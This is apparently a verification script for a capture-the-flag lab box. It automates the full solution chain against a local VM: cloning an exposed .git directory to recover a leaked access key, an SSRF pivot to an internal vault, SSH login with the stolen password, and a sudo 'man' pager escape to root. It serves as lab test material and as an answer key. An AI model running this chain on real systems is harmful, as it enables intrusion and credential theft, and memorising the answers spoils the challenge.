#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Synthesizes two of this game's own
# earlier mechanics (a real git clone against an exposed .git directory,
# an SSRF pivot to an internal-only service) plus a genuinely novel one:
# the 'man' GTFOBins pager escape, which needs a real interactive pty
# and is driven by man_privesc.py (scp'd into the guest by provision.sh).
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2219
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
VAULT_SSH_PASSWORD="Fullstack-Vault-Rotate-77!"
ACCESS_KEY_ID="AKIANIMBUSFULLSTACK01"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-legendary-fullstack:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

fetch_via_ssrf() {
    SSH "curl -s --get --data-urlencode 'url=$1' http://localhost:5000/fetch"
}

echo "== Flag 1-2: plain web recon =="
F1=$(SSH "curl -s http://localhost:5000/docs" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(SSH "curl -s http://localhost:5000/changelog" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3: the legacy static site's robots.txt hint =="
ROBOTS=$(SSH "curl -s http://localhost/robots.txt")
F3=$(echo "$ROBOTS" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
echo "$ROBOTS" | grep -q "Disallow: /.git/" || { echo "robots.txt doesn't hint at /.git/" >&2; exit 1; }

echo "== Flag 4: a real 'git clone' against the exposed .git directory, recovering the access key from history =="
SSH "rm -rf /tmp/gitdump && git clone -q http://localhost/.git /tmp/gitdump"
COMMIT_COUNT=$(SSH "git -C /tmp/gitdump log --all --format=%H" | wc -l)
[ "$COMMIT_COUNT" -ge 2 ] || { echo "expected at least 2 commits in history, got $COMMIT_COUNT" >&2; exit 1; }
FIRST_COMMIT=$(SSH "git -C /tmp/gitdump log --all --format=%H" | tail -1)
SECRETS_YML=$(SSH "git -C /tmp/gitdump show ${FIRST_COMMIT}:secrets.yml")
F4=$(echo "$SECRETS_YML" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"
echo "$SECRETS_YML" | grep -q "$ACCESS_KEY_ID" || { echo "recovered secrets.yml missing the access key" >&2; exit 1; }
HEAD_404=$(SSH "curl -s -o /dev/null -w '%{http_code}' http://localhost/secrets.yml")
[ "$HEAD_404" = "404" ] || { echo "secrets.yml is still live on the site (got $HEAD_404) -- removal commit didn't take" >&2; exit 1; }

echo "== Flag 5: the SSRF reaches the internal-only vault service at all =="
HEALTH=$(fetch_via_ssrf "http://127.0.0.1:8700/vault/health")
F5=$(echo "$HEALTH" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Confirming the vault gate actually gates (wrong credential denied) =="
DENIED=$(fetch_via_ssrf "http://127.0.0.1:8700/vault/get-secret?AccessKeyId=WRONG")
echo "$DENIED" | grep -q "AccessDeniedException" || { echo "vault did not deny a wrong credential" >&2; exit 1; }

echo "== Flag 6: use the recovered access key against the vault =="
SECRET_VALUE=$(fetch_via_ssrf "http://127.0.0.1:8700/vault/get-secret?AccessKeyId=${ACCESS_KEY_ID}")
F6=$(echo "$SECRET_VALUE" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"
echo "$SECRET_VALUE" | grep -q "$VAULT_SSH_PASSWORD" || { echo "vault secret response missing the SSH password" >&2; exit 1; }
echo "$SECRET_VALUE" | grep -q "vault-ops" || { echo "vault secret response missing the username" >&2; exit 1; }

echo "== Flag 7: SSH foothold via the recovered credential =="
F7=$(SSH "sshpass -p '$VAULT_SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null vault-ops@localhost 'cat user.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

SUDO_L=$(SSH "sshpass -p '$VAULT_SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null vault-ops@localhost 'sudo -l'")
echo "$SUDO_L" | grep -q "/usr/bin/man" || { echo "sudo -l doesn't show the man grant" >&2; exit 1; }

echo "== Flag 8-10: the real 'man' GTFOBins pager escape (sudo man man -> !cmd), over an interactive pty =="
SSH "cat > /tmp/man_privesc.py" < scripts/man_privesc.py
AUDIT_OUT=$(SSH "python3 /tmp/man_privesc.py '$VAULT_SSH_PASSWORD' 'cat /var/log/deploy-audit.log'")
F8=$(echo "$AUDIT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | head -1)
check 8 "$F8"

ROOT_OUT=$(SSH "python3 /tmp/man_privesc.py '$VAULT_SSH_PASSWORD' 'cat /root/decommission_notes.txt /root/root.txt' 'id'")
echo "$ROOT_OUT" | grep -q "uid=0(root)" || { echo "man GTFOBins escalation did not reach uid 0: $ROOT_OUT" >&2; exit 1; }
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
